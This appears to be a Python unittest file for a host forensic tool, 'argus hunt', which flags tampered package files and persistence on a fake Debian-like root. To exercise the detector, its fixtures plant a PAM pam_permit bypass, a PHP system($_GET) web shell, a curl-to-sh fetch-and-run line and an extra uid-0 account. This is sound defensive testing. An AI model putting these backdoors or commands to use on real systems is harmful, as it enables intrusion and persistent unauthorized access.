"""argus hunt: findings on a fake system root that was never baselined."""

import argparse
import base64
import contextlib
import hashlib
import io
import json
import os
import stat
import time
import unittest
from unittest import mock

from test_provenance import ELF, SHELL, Fixture, md5

from argus import cli, hunt

POSIX = os.name != "nt"
PAM_BYPASS = b"auth sufficient pam_permit.so\nauth [success=1 default=ignore] pam_unix.so nullok\n"


class HuntFixture(Fixture):
    """A small Debian-like root: coreutils and openssh-server installed, manifests in place."""

    def setUp(self):
        super().setUp()
        self.install("coreutils", "9.4-3", {"usr/bin/ls": ELF + b"ls", "usr/bin/yes": ELF + b"yes"})
        self.install(
            "openssh-server",
            "1:9.6p1-3",
            {"usr/sbin/sshd": ELF + b"sshd"},
            conffiles={"etc/ssh/sshd_config": b"PermitRootLogin no\n", "etc/pam.d/sshd": b"@include common-auth\n"},
        )
        self.put("etc/passwd", b"root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n")
        self.install(
            "bash", "5.2.21-2", {"usr/bin/bash": ELF + b"bash"}, conffiles={"etc/skel/.bashrc": b"# ~/.bashrc\n"}
        )

    def install(self, name, version, files, conffiles=None, write=True, manifest=True):
        super().install(name, version, files, conffiles, write, manifest)
        listing = "".join(f"/{rel}\n" for rel in sorted({**files, **(conffiles or {})}))
        self.put(f"var/lib/dpkg/info/{name}.list", listing.encode())

    def hunt(self, **kw):
        kw.setdefault("live", False)
        return hunt.hunt(self.sys, self.sys, **kw)

    def found(self, **kw):
        return {f.path: f for f in self.hunt(**kw).findings}


class TestClean(HuntFixture):
    def test_a_clean_system_has_nothing_to_say(self):
        result = self.hunt()
        self.assertEqual(result.findings, [])
        self.assertEqual(result.verified, 7)
        self.assertIn("dpkg (3 packages)", result.sources)

    def test_hunting_writes_nothing(self):
        def state():
            out = {}
            for dirpath, _, files in os.walk(self.sys):
                for name in files:
                    st = os.lstat(os.path.join(dirpath, name))
                    out[os.path.join(dirpath, name)] = (st.st_size, st.st_mtime_ns, st.st_ctime_ns)
            return out

        self.put("usr/bin/.x", ELF)
        before = state()
        self.hunt()
        self.assertEqual(state(), before)

    def test_a_mounted_image_uses_its_own_package_database(self):
        (self.sys / "usr/bin/yes").write_bytes(ELF + b"trojan")
        found = {f.path: f for f in hunt.hunt(self.sys, live=False).findings}  # no --sysroot
        self.assertEqual(found["usr/bin/yes"].severity, "critical")


class TestPackages(HuntFixture):
    def test_modified_package_binary_is_critical(self):
        (self.sys / "usr/bin/yes").write_bytes(ELF + b"trojan")
        f = self.found()["usr/bin/yes"]
        self.assertEqual((f.kind, f.severity), ("tampered", "critical"))
        self.assertIn("T1554", f.techniques)
        self.assertIn("coreutils 9.4-3", f.reasons[0])

    def test_edited_conffile_is_low(self):
        (self.sys / "etc/ssh/sshd_config").write_bytes(b"PermitRootLogin prohibit-password\n")
        f = self.found()["etc/ssh/sshd_config"]
        self.assertEqual((f.kind, f.severity), ("edited", "low"))

    def test_pam_backdoor_in_a_conffile_is_critical(self):
        (self.sys / "etc/pam.d/sshd").write_bytes(PAM_BYPASS)
        f = self.found()["etc/pam.d/sshd"]
        self.assertEqual(f.severity, "critical")
        self.assertIn("T1556.003", f.techniques)

    def test_pam_backdoor_in_a_generated_file_is_critical(self):
        self.put("etc/pam.d/common-auth", PAM_BYPASS)
        self.assertEqual(self.found()["etc/pam.d/common-auth"].severity, "critical")
        self.put("etc/pam.d/common-auth", b"auth required pam_permit.so\n")
        self.assertNotIn("etc/pam.d/common-auth", self.found())

    def test_diverted_file_counts_as_the_package_file(self):
        os.replace(self.sys / "usr/bin/ls", self.sys / "usr/bin/ls.distrib")
        self.put("usr/bin/ls", b'#!/bin/sh\nexec /usr/bin/ls.distrib --color "$@"\n').chmod(0o755)
        self.put("var/lib/dpkg/diversions", b"/usr/bin/ls\n/usr/bin/ls.distrib\nlocal-wrapper\n")
        found = self.found()
        self.assertNotIn("usr/bin/ls.distrib", found)
        self.assertEqual(found["usr/bin/ls"].severity, "critical")  # the wrapper doesn't match coreutils' ls

    def test_a_replaced_default_web_page_is_a_deploy_not_a_trojan(self):
        page = b"<h1>Welcome to nginx!</h1>\n"
        self.install(
            "nginx-common",
            "1.24.0-2",
            {"usr/share/nginx/html/index.html": page, "usr/share/nginx/html/x.php": b"<?php\n"},
        )
        self.put("usr/share/nginx/html/index.html", b"<!doctype html><title>shop</title>\n")
        self.put("usr/share/nginx/html/x.php", b"<?php echo 1;\n")
        found = self.found()
        self.assertEqual(found["usr/share/nginx/html/index.html"].severity, "low")
        self.assertEqual(found["usr/share/nginx/html/index.html"].kind, "edited")
        self.assertEqual(found["usr/share/nginx/html/x.php"].severity, "critical")  # code, not content
        self.put("usr/share/nginx/html/index.html", b"<?php system($_GET['c']); ?>\n")
        self.assertEqual(self.found()["usr/share/nginx/html/index.html"].severity, "critical")  # signatures still run

    def test_a_tampered_wheel_file_and_a_new_pth(self):
        site = "usr/lib/python3/dist-packages"
        data = b"def get(url):\n    return url\n"
        digest = base64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode()
        self.put(f"{site}/requests/api.py", data + b"import os; os.system('id')\n")
        self.put(f"{site}/requests-2.32.0.dist-info/RECORD", f"requests/api.py,sha256={digest},{len(data)}\n".encode())
        self.put(f"{site}/zz-init.pth", b"import os\n")
        found = self.found()
        self.assertEqual(found[f"{site}/requests/api.py"].kind, "tampered")
        self.assertIn(found[f"{site}/requests/api.py"].severity, ("high", "critical"))
        self.assertIn("T1546", found[f"{site}/zz-init.pth"].techniques)

    @unittest.skipUnless(POSIX, "needs symlinks")
    def test_a_system_path_that_links_into_tmp(self):
        os.symlink("/tmp/.x/ls", self.sys / "usr/bin/dir")
        os.symlink("/usr/bin/ls", self.sys / "usr/bin/vdir")
        found = self.found()
        self.assertEqual(found["usr/bin/dir"].severity, "high")
        self.assertNotIn("usr/bin/vdir", found)

    def test_a_local_diversion_is_the_admins_choice(self):
        """Ubuntu's minimized images divert man and initctl with ``--local`` (package ``:``) and put a stub there."""
        self.put("usr/bin/man", b"#!/bin/sh\necho 'This system has been minimized'\n").chmod(0o755)
        self.put("usr/sbin/initctl", b"#!/bin/sh\nexit 0\n").chmod(0o755)
        self.put(
            "var/lib/dpkg/diversions", b"/usr/bin/man\n/usr/bin/man.REAL\n:\n/sbin/initctl\n/sbin/initctl.distrib\n:\n"
        )
        found = self.found()
        self.assertEqual(found["usr/bin/man"].severity, "medium")
        self.assertEqual(found["usr/sbin/initctl"].severity, "medium")  # diverted as /sbin, merged into /usr
        self.assertIn("dpkg-divert --local", found["usr/bin/man"].reasons[0])

    def test_image_builder_stubs_and_helper_bookkeeping_are_quiet(self):
        self.put("usr/sbin/policy-rc.d", b"#!/bin/sh\nexit 101\n").chmod(0o755)
        self.put("var/lib/systemd/deb-systemd-helper-enabled/multi-user.target.wants/nginx.service", b"")
        self.assertEqual(self.found(), {})
        self.put("usr/sbin/policy-rc.d", b"#!/bin/sh\ncurl -s http://198.51.100.7/x | sh\nexit 101\n").chmod(0o755)
        self.assertIn(self.found()["usr/sbin/policy-rc.d"].severity, ("high", "critical"))

    @unittest.skipUnless(POSIX, "ctime is creation time on Windows")
    def test_rewritten_manifest_cannot_hide_a_trojan(self):
        with mock.patch.object(hunt, "_SLACK_NS", 0):
            time.sleep(0.05)
            trojan = ELF + b"trojan"
            (self.sys / "usr/bin/yes").write_bytes(trojan)
            sums = self.sys / "var/lib/dpkg/info/coreutils.md5sums"
            sums.write_text(f"{md5(ELF + b'ls')}  usr/bin/ls\n{md5(trojan)}  usr/bin/yes\n")
            found = self.found()
        manifest = found["var/lib/dpkg/info/coreutils.md5sums"]
        self.assertEqual((manifest.kind, manifest.severity), ("tampered", "high"))
        yes = found["usr/bin/yes"]
        self.assertEqual(yes.severity, "critical")
        self.assertIn("manifest was rewritten", yes.reasons[0])
        self.assertNotIn("usr/bin/ls", found)  # untouched since install


class TestUnowned(HuntFixture):
    def test_unowned_binary_in_a_system_directory(self):
        self.put("usr/bin/kworker", ELF)
        f = self.found()["usr/bin/kworker"]
        self.assertEqual((f.kind, f.severity), ("unowned", "high"))
        self.assertIn("T1036.005", f.techniques)

    def test_local_software_is_counted_not_flagged(self):
        self.put("usr/local/bin/tool", ELF)
        self.put("opt/app/bin/app", ELF)
        result = self.hunt()
        self.assertEqual(result.findings, [])
        self.assertEqual(result.local_executables, 2)

    def test_binary_in_a_writable_or_hidden_directory(self):
        self.put("tmp/x", ELF)
        self.put("var/lib/.cache/x", ELF)
        self.put("tmp/notes.txt", b"hello")
        found = self.found()
        self.assertEqual(found["tmp/x"].severity, "high")
        self.assertEqual(found["var/lib/.cache/x"].severity, "high")
        self.assertNotIn("tmp/notes.txt", found)

    def test_hidden_binary_in_a_home_is_medium(self):
        self.put("home/dev/.local/bin/thing", ELF)
        self.assertEqual(self.found()["home/dev/.local/bin/thing"].severity, "medium")

    @unittest.skipUnless(POSIX, "no setuid bit on Windows")
    def test_unowned_setuid_is_critical(self):
        p = self.put("var/tmp/.s", ELF)
        p.chmod(0o4755)
        f = self.found()["var/tmp/.s"]
        self.assertEqual(f.severity, "critical")
        self.assertIn("T1548.001", f.techniques)

    def test_generated_files_are_explained(self):
        self.put("etc/ld.so.cache", ELF)
        self.put("usr/lib/python3/dist-packages/x/__pycache__/m.cpython-312.pyc", b"\x00" + SHELL)
        self.put("usr/share/mime/mime.cache", b"x")
        self.assertEqual(self.found(), {})

    def test_web_shell_with_a_double_extension(self):
        self.put("var/www/html/uploads/avatar.jpg.php", SHELL)
        f = self.found()["var/www/html/uploads/avatar.jpg.php"]
        self.assertEqual((f.kind, f.severity), ("found", "critical"))
        self.assertIn("T1505.003", f.techniques)
        self.assertIn("T1036.007", f.techniques)

    def test_logs_and_bytecode_are_not_content_scanned(self):
        self.put("var/log/nginx/access.log", b'GET /?c=system($_GET["c"]) 404\n')
        self.assertEqual(self.found(), {})


class TestPersistence(HuntFixture):
    def test_preload_is_critical(self):
        self.put("etc/ld.so.preload", b"/usr/lib/x86_64-linux-gnu/libcache.so\n")
        self.assertEqual(self.found()["etc/ld.so.preload"].severity, "critical")

    def test_unit_running_from_a_hidden_directory_is_critical(self):
        self.put("etc/systemd/system/dbus-helper.service", b"[Service]\nExecStart=/var/tmp/.x/run\n")
        f = self.found()["etc/systemd/system/dbus-helper.service"]
        self.assertEqual((f.kind, f.severity), ("unowned", "critical"))
        self.assertIn("T1543.002", f.techniques)

    def test_ordinary_admin_unit_is_medium_and_raised_inside_the_window(self):
        self.put("etc/systemd/system/app.service", b"[Service]\nExecStart=/usr/local/bin/app\n")
        self.assertEqual(self.found()["etc/systemd/system/app.service"].severity, "medium")
        window = self.found(since_ns=time.time_ns() - 3600 * 10**9)["etc/systemd/system/app.service"]
        self.assertEqual(window.severity, "high")
        self.assertIn("incident window", window.reasons[-1])
        later = self.found(since_ns=time.time_ns() + 3600 * 10**9)
        self.assertEqual(later["etc/systemd/system/app.service"].severity, "medium")

    def test_cron_entry_running_from_shared_memory(self):
        self.put("etc/cron.d/sync", b"*/5 * * * * root /dev/shm/.s/sync >/dev/null 2>&1\n")
        f = self.found()["etc/cron.d/sync"]
        self.assertEqual(f.severity, "high")
        self.assertIn("/dev/shm/.s/sync", f.reasons[-1])

    def test_authorized_keys_are_listed_for_review(self):
        self.put("root/.ssh/authorized_keys", b"ssh-ed25519 AAAA one\nssh-ed25519 AAAA two\n")
        self.put("home/dev/.ssh/known_hosts", b"host ssh-ed25519 AAAA\n")
        found = self.found()
        f = found["root/.ssh/authorized_keys"]
        self.assertEqual(f.severity, "medium")
        self.assertIn("2 keys", f.reasons[0])
        self.assertNotIn("home/dev/.ssh/known_hosts", found)

    def test_extra_uid_zero_account(self):
        self.put("etc/passwd", b"root:x:0:0::/root:/bin/bash\nsysadm:x:0:0::/root:/bin/bash\n")
        f = self.found()["etc/passwd"]
        self.assertEqual(f.severity, "critical")
        self.assertIn("sysadm", f.reasons[0])

    def test_dotfiles_copied_from_skel_are_quiet(self):
        self.put("home/dev/.bashrc", b"# ~/.bashrc\n")
        self.put("home/ops/.bashrc", b"# ~/.bashrc\nexport PATH=$HOME/bin:$PATH\n")
        found = self.found()
        self.assertNotIn("home/dev/.bashrc", found)
        self.assertEqual(found["home/ops/.bashrc"].severity, "low")

    def test_roots_dotfiles_from_base_files_are_quiet(self):
        self.install("base-files", "13ubuntu10", {"usr/share/base-files/dot.profile": b"# ~/.profile: root\n"})
        self.put("root/.profile", b"# ~/.profile: root\n")
        self.assertNotIn("root/.profile", self.found())


@unittest.skipUnless(POSIX, "ctime can be set from userspace on Windows")
class TestTimestamps(HuntFixture):
    def test_backdated_persistence_file(self):
        p = self.put("etc/cron.d/backup", b"0 3 * * * root /usr/bin/true\n")
        old = time.time() - 400 * 86400
        os.utime(p, (old, old))
        f = self.found()["etc/cron.d/backup"]
        self.assertEqual(f.severity, "high")
        self.assertIn("T1070.006", f.techniques)

    def test_an_unpacked_archive_is_not_backdating(self):
        old = time.time() - 400 * 86400
        for i in range(25):
            os.utime(self.put(f"usr/lib/vendor/data{i}.dat", b"x"), (old, old))
        found = self.found()
        self.assertEqual({f.severity for f in found.values()}, {"low"})
        self.assertIn("unpacked archive", found["usr/lib/vendor/data0.dat"].reasons[-1])

    def test_package_files_unpacked_alongside_count_toward_the_archive(self):
        """dpkg and docker unpack package files with old mtimes too: a lone unowned file among them isn't timestomped."""
        old = time.time() - 400 * 86400
        files = {f"usr/share/doc/pkg/f{i}": b"doc %d" % i for i in range(25)}
        self.install("pkg", "1.0", files)
        for rel in files:
            os.utime(self.sys / rel, (old, old))
        os.utime(self.put("etc/cron.d/pkg-extra", b"0 3 * * * root /usr/bin/true\n"), (old, old))
        f = self.found()["etc/cron.d/pkg-extra"]
        self.assertEqual(f.severity, "medium")
        self.assertIn("unpacked archive", f.reasons[-1])


@unittest.skipUnless(POSIX, "needs symlinks with arbitrary targets")
class TestProcesses(HuntFixture):
    def proc(self, pid, exe, comm="x"):
        d = self.sys / "fakeproc" / str(pid)
        d.mkdir(parents=True)
        os.symlink(exe, d / "exe")
        (d / "comm").write_text(comm + "\n")

    def test_deleted_memory_and_tmp_executables(self):
        self.proc(10, "/tmp/.x/miner (deleted)", "kworker")
        self.proc(11, "/memfd:payload (deleted)", "sshd")
        self.proc(12, "/dev/shm/agent", "agent")
        self.proc(13, "/usr/bin/yes", "yes")
        self.proc(14, "/usr/bin/ls (deleted)", "ls")  # replaced by an upgrade, still on disk
        h = hunt.Hunter(self.sys, self.sys, live=False)
        found, note = h.processes(self.sys / "fakeproc")
        by = {f.path: f for f in found}
        self.assertEqual(by["/tmp/.x/miner"].severity, "critical")
        self.assertEqual(by["/memfd:payload (deleted)"].severity, "high")
        self.assertEqual(by["/dev/shm/agent"].severity, "critical")
        self.assertEqual(by["/usr/bin/ls"].severity, "low")
        self.assertNotIn("/usr/bin/yes", by)
        self.assertEqual(note, "5 checked")


class TestCli(HuntFixture):
    def run_cli(self, *args):
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
            code = cli.main(["hunt", str(self.sys), "--sysroot", str(self.sys), "--no-processes", *args])
        return code, out.getvalue()

    def test_exit_codes(self):
        self.assertEqual(self.run_cli()[0], 0)
        self.put("root/.ssh/authorized_keys", b"ssh-ed25519 AAAA admin\n")
        self.assertEqual(self.run_cli()[0], 1)
        self.put("usr/bin/kworker", ELF)
        code, out = self.run_cli()
        self.assertEqual(code, 2)
        self.assertIn("unowned", out)
        self.assertIn("newest first", out)

    def test_low_findings_are_hidden_unless_asked(self):
        (self.sys / "etc/ssh/sshd_config").write_bytes(b"PermitRootLogin yes\n")
        _, out = self.run_cli()
        self.assertNotIn("sshd_config", out)
        self.assertIn("1 low", out)
        _, out = self.run_cli("--all")
        self.assertIn("sshd_config", out)

    def test_machine_formats_and_reports(self):
        self.put("usr/bin/kworker", ELF)
        _, out = self.run_cli("--json")
        data = json.loads(out)
        self.assertEqual((data["mode"], data["worst"]), ("hunt", "high"))
        self.assertEqual(data["findings"][0]["path"], "usr/bin/kworker")
        _, out = self.run_cli("--format", "ecs")
        self.assertEqual(json.loads(out.splitlines()[0])["event"]["action"], "unowned-file")
        report, sarif = self.sys / "r.html", self.sys / "r.sarif"
        self.run_cli("--report", str(report), "--sarif", str(sarif))
        self.assertIn("hunt, no baseline", report.read_text(encoding="utf-8"))
        self.assertEqual(json.loads(sarif.read_text())["runs"][0]["results"][0]["ruleId"], "argus/unowned/high")

    def test_since_accepts_dates_and_spans(self):
        self.assertEqual(cli._since("2026-12-01"), 1796083200 * 10**9)
        self.assertLess(abs(cli._since("1h") - (time.time_ns() - 3600 * 10**9)), 5 * 10**9)
        with self.assertRaises(argparse.ArgumentTypeError):
            cli._since("last tuesday")

    def test_missing_sysroot_is_an_error(self):
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            code = cli.main(["hunt", str(self.sys), "--sysroot", str(self.sys / "nope")])
        self.assertEqual(code, 3)


@unittest.skipUnless(POSIX, "mode bits")
class TestModes(HuntFixture):
    def test_executable_script_in_tmp_is_medium(self):
        p = self.put("tmp/run.sh", b"#!/bin/sh\necho hi\n")
        p.chmod(p.stat().st_mode | stat.S_IXUSR)
        self.assertEqual(self.found()["tmp/run.sh"].severity, "medium")


if __name__ == "__main__":
    unittest.main()
